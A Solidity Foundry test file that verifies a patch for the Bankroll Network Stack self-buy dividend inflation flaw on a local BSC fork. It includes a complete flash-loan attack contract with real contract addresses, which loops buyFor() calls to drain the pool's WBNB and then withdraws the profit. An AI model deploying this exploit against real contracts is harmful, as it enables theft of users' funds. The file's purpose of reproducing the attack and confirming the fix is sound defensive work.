// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Bankroll Network Stack (Sep 2024) self-buy dividend inflation.
//
// The fix (patch/fix.diff): buyFor() pulls the WBNB from msg.sender instead of from
// _customerAddress (the shares still go to _customerAddress). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-09-Bankroll_exp --match-path test/Bankroll_patch.sol -vv

interface IWBNBLike {
    function approve(address guy, uint256 wad) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function deposit() external payable;
}

interface IPoolV3 {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IBankroll {
    function buy(uint256 buy_amount) external returns (uint256);
    function buyFor(address _customerAddress, uint256 buy_amount) external returns (uint256);
    function myTokens() external view returns (uint256);
    function balanceOf(address _customerAddress) external view returns (uint256);
    function sell(uint256 _amountOfTokens) external;
    function dividendsOf(address _customerAddress) external view returns (uint256);
    function withdraw() external;
}

IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IPoolV3 constant POOL = IPoolV3(0x36696169C63e42cd08ce11f5deeBbCeBae652050);
IBankroll constant BANKROLL = IBankroll(0x564D4126AF2B195fFAa7fB470ED658b1D9D07A54);

/// The DeFiHackLabs attack from test/Bankroll_exp.sol, moved into its own contract so it
/// can run against both versions (same calls, same amounts, same 2,810-iteration loop).
contract BankrollAttacker {
    uint256 internal borrowAmount;

    function attack() external {
        borrowAmount = 16_000 ether;
        POOL.flash(address(this), 0, borrowAmount, "0x01");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256 fee1, bytes memory) external {
        WBNB.approve(address(BANKROLL), type(uint256).max);
        BANKROLL.buyFor(address(this), WBNB.balanceOf(address(this)));

        uint256 balBankRoll = WBNB.balanceOf(address(BANKROLL));
        for (uint256 i = 0; i < 2810; i++) {
            BANKROLL.buyFor(address(BANKROLL), balBankRoll);
        }

        BANKROLL.sell(BANKROLL.myTokens());
        BANKROLL.withdraw();
        WBNB.transfer(address(POOL), borrowAmount + fee0 + fee1);
    }

    receive() external payable {}
}

contract BankrollPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x564d4126af2b195ffaa7fb470ed658b1d9d07a54.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 42_481_611 - 1);
        vm.label(address(BANKROLL), "BankrollNetworkStack");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(POOL), "PancakeV3Pool");
    }

    function _applyPatch() internal {
        vm.etch(address(BANKROLL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _fund(address who, uint256 amount) internal {
        vm.deal(who, amount);
        vm.prank(who);
        WBNB.deposit{value: amount}();
    }

    /// Control: the unpatched contract is drained (same attack, same fork block).
    function test_vulnerable_selfBuyDrainsPool() public {
        uint256 poolBefore = WBNB.balanceOf(address(BANKROLL));
        BankrollAttacker attacker = new BankrollAttacker();
        attacker.attack();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: Bankroll WBNB before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: Bankroll WBNB after", WBNB.balanceOf(address(BANKROLL)), 18);
        assertGt(profit, 400 ether, "vulnerable Bankroll should be drained");
        assertLt(WBNB.balanceOf(address(BANKROLL)), poolBefore - 400 ether, "pool loses the profit");
    }

    /// The patched contract: the first self-buy has to be paid by the caller, which holds no
    /// WBNB, so the whole flash-loan attack reverts and the pool keeps every wei.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = WBNB.balanceOf(address(BANKROLL));
        BankrollAttacker attacker = new BankrollAttacker();
        vm.expectRevert(bytes(""));
        attacker.attack();
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: Bankroll WBNB before", poolBefore, 18);
        emit log_named_decimal_uint("patched: Bankroll WBNB after", WBNB.balanceOf(address(BANKROLL)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(WBNB.balanceOf(address(BANKROLL)), poolBefore, "pool keeps its WBNB");
        assertEq(BANKROLL.balanceOf(address(attacker)), 0, "no shares booked");
    }

    /// Even without the flash loan, a self-buy can no longer be paid by the contract:
    /// a caller with WBNB who points buyFor() at the contract pays for it with its own WBNB.
    function test_patched_selfBuyIsPaidByCaller() public {
        _applyPatch();
        address carol = makeAddr("carol");
        _fund(carol, 10 ether);
        uint256 poolBefore = WBNB.balanceOf(address(BANKROLL));

        vm.startPrank(carol);
        WBNB.approve(address(BANKROLL), type(uint256).max);
        BANKROLL.buyFor(address(BANKROLL), 10 ether);
        vm.stopPrank();

        assertEq(WBNB.balanceOf(carol), 0, "carol paid for the buy");
        assertEq(WBNB.balanceOf(address(BANKROLL)), poolBefore + 10 ether, "the WBNB really came in");
    }

    /// The patch keeps buy() and gifting a buy working, and stops spending other people's allowances.
    function test_patched_buyAndBuyForStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address victim = makeAddr("victim");
        _fund(alice, 20 ether);
        _fund(victim, 5 ether);
        vm.prank(victim);
        WBNB.approve(address(BANKROLL), type(uint256).max); // a standing allowance

        uint256 poolBefore = WBNB.balanceOf(address(BANKROLL));

        vm.startPrank(alice);
        WBNB.approve(address(BANKROLL), type(uint256).max);
        // buy(): 10 WBNB in, 10% entry fee -> 9 shares for alice
        BANKROLL.buy(10 ether);
        assertEq(BANKROLL.balanceOf(alice), 9 ether, "buy() credits alice");
        // buyFor(): alice pays, bob gets the shares
        BANKROLL.buyFor(bob, 10 ether);
        assertEq(BANKROLL.balanceOf(bob), 9 ether, "buyFor() credits bob");
        vm.stopPrank();
        assertEq(WBNB.balanceOf(alice), 0, "alice paid both buys");
        assertEq(WBNB.balanceOf(address(BANKROLL)), poolBefore + 20 ether, "pool received 20 WBNB");

        // Nobody can make a buy that is paid from the victim's allowance any more.
        address mallory = makeAddr("mallory");
        vm.prank(mallory);
        vm.expectRevert(bytes(""));
        BANKROLL.buyFor(victim, 5 ether);
        assertEq(WBNB.balanceOf(victim), 5 ether, "victim's WBNB untouched");

        // Bob can sell and withdraw what alice bought him.
        vm.startPrank(bob);
        BANKROLL.sell(9 ether);
        uint256 owed = BANKROLL.dividendsOf(bob);
        BANKROLL.withdraw();
        vm.stopPrank();
        assertEq(WBNB.balanceOf(bob), owed, "bob withdraws his proceeds");
        assertGe(owed, 8.1 ether, "at least 9 shares minus the 10% exit fee");
    }
}
